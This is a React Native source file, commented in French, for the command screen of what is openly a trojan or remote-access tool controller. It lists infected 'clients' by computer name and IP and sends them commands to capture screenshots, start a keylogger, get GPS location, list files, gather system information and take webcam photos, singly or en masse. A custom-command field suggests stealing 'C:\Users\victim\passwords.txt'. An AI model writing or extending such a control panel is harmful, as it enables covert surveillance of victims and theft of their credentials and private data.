/**
 * ÉCRAN DES COMMANDES
 * ===================
 * Interface pour envoyer des commandes aux clients
 */

import React, {useState, useEffect} from 'react';
import {
  View,
  StyleSheet,
  ScrollView,
  Alert,
  FlatList,
} from 'react-native';
import {
  Card,
  Title,
  Paragraph,
  Button,
  TextInput,
  Chip,
  List,
  RadioButton,
  Switch,
} from 'react-native-paper';
import Icon from 'react-native-vector-icons/MaterialCommunityIcons';

import TrojanService from '../services/TrojanService';

const CommandsScreen = () => {
  const [selectedClient, setSelectedClient] = useState('all');
  const [clients, setClients] = useState([]);
  const [commandHistory, setCommandHistory] = useState([]);
  const [customCommand, setCustomCommand] = useState('');
  const [autoExecute, setAutoExecute] = useState(false);

  useEffect(() => {
    loadClients();
    loadCommandHistory();
  }, []);

  const loadClients = async () => {
    try {
      const clientsList = await TrojanService.getClients();
      setClients(clientsList);
    } catch (error) {
      console.error('Erreur chargement clients:', error);
    }
  };

  const loadCommandHistory = () => {
    // Historique simulé des commandes
    const history = [
      {
        id: '1',
        command: 'screenshot',
        clientId: 'client_001',
        timestamp: '14:32:15',
        status: 'success',
        response: 'Capture d\'écran sauvée (1920x1080)'
      },
      {
        id: '2',
        command: 'keylog',
        clientId: 'all',
        timestamp: '14:28:42',
        status: 'success', 
        response: '3 clients activés'
      },
      {
        id: '3',
        command: 'download passwords.txt',
        clientId: 'client_002',
        timestamp: '14:25:18',
        status: 'error',
        response: 'Fichier non trouvé'
      }
    ];
    
    setCommandHistory(history);
  };

  const executeCommand = async (command, params = {}) => {
    try {
      Alert.alert(
        '⚠️ Confirmer l\'exécution',
        `Êtes-vous sûr de vouloir exécuter "${command}" sur ${selectedClient === 'all' ? 'tous les clients' : selectedClient}?`,
        [
          {text: 'Annuler', style: 'cancel'},
          {
            text: 'Exécuter',
            style: 'destructive',
            onPress: async () => {
              let result;
              if (selectedClient === 'all') {
                result = await TrojanService.sendGlobalCommand(command, params);
                Alert.alert('✅ Commande globale envoyée', `Exécutée sur ${result.length} clients`);
              } else {
                result = await TrojanService.sendCommand(selectedClient, command, params);
                Alert.alert(
                  result.success ? '✅ Succès' : '❌ Échec',
                  result.success ? 'Commande exécutée avec succès' : result.error
                );
              }
              
              // Ajouter à l'historique
              const newHistoryItem = {
                id: Date.now().toString(),
                command,
                clientId: selectedClient,
                timestamp: new Date().toLocaleTimeString(),
                status: result.success ? 'success' : 'error',
                response: result.success ? 'Exécutée avec succès' : result.error
              };
              
              setCommandHistory([newHistoryItem, ...commandHistory]);
            }
          }
        ]
      );
    } catch (error) {
      Alert.alert('❌ Erreur', 'Impossible d\'exécuter la commande');
    }
  };

  const CommandButton = ({title, command, icon, color, description}) => (
    <Card style={styles.commandCard}>
      <Card.Content>
        <View style={styles.commandHeader}>
          <Icon name={icon} size={32} color={color} />
          <View style={styles.commandInfo}>
            <Title style={styles.commandTitle}>{title}</Title>
            <Paragraph style={styles.commandDesc}>{description}</Paragraph>
          </View>
        </View>
        <Button
          mode="contained"
          onPress={() => executeCommand(command)}
          style={[styles.executeButton, {backgroundColor: color}]}>
          Exécuter
        </Button>
      </Card.Content>
    </Card>
  );

  const HistoryItem = ({item}) => (
    <List.Item
      title={item.command}
      description={`${item.clientId} • ${item.timestamp}`}
      right={() => (
        <Chip
          mode="outlined"
          icon={item.status === 'success' ? 'check' : 'close'}
          style={[
            styles.statusChip,
            {borderColor: item.status === 'success' ? '#27ae60' : '#e74c3c'}
          ]}>
          {item.status === 'success' ? 'Succès' : 'Échec'}
        </Chip>
      )}
      left={(props) => (
        <Icon
          name={item.status === 'success' ? 'check-circle' : 'alert-circle'}
          size={24}
          color={item.status === 'success' ? '#27ae60' : '#e74c3c'}
          style={props.style}
        />
      )}
    />
  );

  return (
    <ScrollView style={styles.container}>
      
      {/* Sélection du client cible */}
      <Card style={styles.targetCard}>
        <Card.Content>
          <Title>🎯 Client Cible</Title>
          <View style={styles.clientSelector}>
            <RadioButton.Group
              onValueChange={setSelectedClient}
              value={selectedClient}>
              <View style={styles.radioItem}>
                <RadioButton value="all" />
                <Paragraph>Tous les clients ({clients.length})</Paragraph>
              </View>
              {clients.map(client => (
                <View key={client.id} style={styles.radioItem}>
                  <RadioButton value={client.id} />
                  <Paragraph>{client.computerName} ({client.ip})</Paragraph>
                  <Chip 
                    compact 
                    mode="outlined"
                    style={[
                      styles.clientStatusChip,
                      {borderColor: client.status === 'active' ? '#27ae60' : '#7f8c8d'}
                    ]}>
                    {client.status}
                  </Chip>
                </View>
              ))}
            </RadioButton.Group>
          </View>
          </Card.Content>
        </Card>

      {/* Commandes prédéfinies */}
      <Title style={styles.sectionTitle}>⚡ Commandes Rapides</Title>

      <CommandButton
        title="Capture d'écran"
        command="screenshot"
        icon="camera"
        color="#3498db"
        description="Capturer l'écran actuel du client"
      />

      <CommandButton
        title="Keylogger"
        command="keylog"
        icon="keyboard"
        color="#f39c12"
        description="Activer l'enregistrement des frappes clavier"
      />

      <CommandButton
        title="Géolocalisation"
        command="location"
        icon="map-marker"
        color="#27ae60"
        description="Obtenir la position GPS du client"
      />

      <CommandButton
        title="Liste des fichiers"
        command="list_files"
        icon="folder"
        color="#9b59b6"
        description="Lister les fichiers du répertoire utilisateur"
      />

      <CommandButton
        title="Informations système"
        command="sysinfo"
        icon="information"
        color="#34495e"
        description="Collecter les informations détaillées du système"
      />

      <CommandButton
        title="Webcam"
        command="webcam"
        icon="video"
        color="#e74c3c"
        description="Activer la webcam et prendre une photo"
      />

      {/* Commande personnalisée */}
      <Card style={styles.customCard}>
        <Card.Content>
          <Title>🛠️ Commande Personnalisée</Title>
          <TextInput
            label="Commande à exécuter"
            value={customCommand}
            onChangeText={setCustomCommand}
            mode="outlined"
            placeholder="Ex: download C:\Users\victim\passwords.txt"
            multiline
            style={styles.customInput}
          />
          <View style={styles.customOptions}>
            <View style={styles.switchRow}>
              <Paragraph>Exécution automatique</Paragraph>
              <Switch value={autoExecute} onValueChange={setAutoExecute} />
            </View>
          </View>
          <Button
            mode="contained"
            onPress={() => {
              if (customCommand.trim()) {
                executeCommand(customCommand.trim());
                setCustomCommand('');
              }
            }}
            disabled={!customCommand.trim()}
            style={styles.customButton}>
            Exécuter Commande
          </Button>
        </Card.Content>
      </Card>

      {/* Historique des commandes */}
      <Card style={styles.historyCard}>
        <Card.Content>
          <Title>📋 Historique des Commandes</Title>
          {commandHistory.length > 0 ? (
            <FlatList
              data={commandHistory}
              keyExtractor={(item) => item.id}
              renderItem={({item}) => <HistoryItem item={item} />}
              scrollEnabled={false}
            />
          ) : (
            <Paragraph style={styles.noHistory}>
              Aucune commande exécutée récemment
            </Paragraph>
          )}
        </Card.Content>
      </Card>

      {/* Actions de masse */}
      <Card style={styles.massCard}>
        <Card.Content>
          <Title>🌐 Actions de Masse</Title>
          <Paragraph style={styles.massDesc}>
            Exécuter des actions sur tous les clients actifs simultanément
          </Paragraph>
          <View style={styles.massButtons}>
            <Button
              mode="outlined"
              icon="camera-burst"
              onPress={() => executeCommand('screenshot')}
              style={styles.massButton}>
              Screenshots
            </Button>
            <Button
              mode="outlined"  
              icon="keyboard-variant"
              onPress={() => executeCommand('keylog')}
              style={styles.massButton}>
              Keyloggers
            </Button>
            <Button
              mode="outlined"
              icon="map"
              onPress={() => executeCommand('location')}
              style={styles.massButton}>
              Localisation
            </Button>
          </View>
        </Card.Content>
      </Card>

    </ScrollView>
  );
};

const styles = StyleSheet.create({
  container: {
    flex: 1,
    backgroundColor: '#2c3e50',
    padding: 16,
  },
  targetCard: {
    marginBottom: 16,
    backgroundColor: '#34495e',
  },
  clientSelector: {
    marginTop: 12,
  },
  radioItem: {
    flexDirection: 'row',
    alignItems: 'center',
    marginVertical: 4,
  },
  clientStatusChip: {
    marginLeft: 'auto',
    height: 24,
  },
  sectionTitle: {
    color: '#ecf0f1',
    marginVertical: 16,
    fontSize: 18,
  },
  commandCard: {
    marginBottom: 12,
    backgroundColor: '#34495e',
  },
  commandHeader: {
    flexDirection: 'row',
    alignItems: 'center',
    marginBottom: 12,
  },
  commandInfo: {
    flex: 1,
    marginLeft: 12,
  },
  commandTitle: {
    color: '#ecf0f1',
    fontSize: 16,
    marginBottom: 4,
  },
  commandDesc: {
    color: '#bdc3c7',
    fontSize: 12,
  },
  executeButton: {
    marginTop: 8,
  },
  customCard: {
    marginVertical: 16,
    backgroundColor: '#34495e',
  },
  customInput: {
    marginVertical: 12,
  },
  customOptions: {
    marginVertical: 8,
  },
  switchRow: {
    flexDirection: 'row',
    justifyContent: 'space-between',
    alignItems: 'center',
  },
  customButton: {
    marginTop: 12,
    backgroundColor: '#e74c3c',
  },
  historyCard: {
    marginVertical: 16,
    backgroundColor: '#34495e',
  },
  noHistory: {
    textAlign: 'center',
    color: '#7f8c8d',
    fontStyle: 'italic',
    marginTop: 12,
  },
  statusChip: {
    height: 24,
  },
  massCard: {
    marginVertical: 16,
    backgroundColor: '#34495e',
  },
  massDesc: {
    color: '#bdc3c7',
    marginBottom: 12,
  },
  massButtons: {
    flexDirection: 'row',
    justifyContent: 'space-around',
  },
  massButton: {
    flex: 1,
    marginHorizontal: 4,
  },
});

export default CommandsScreen;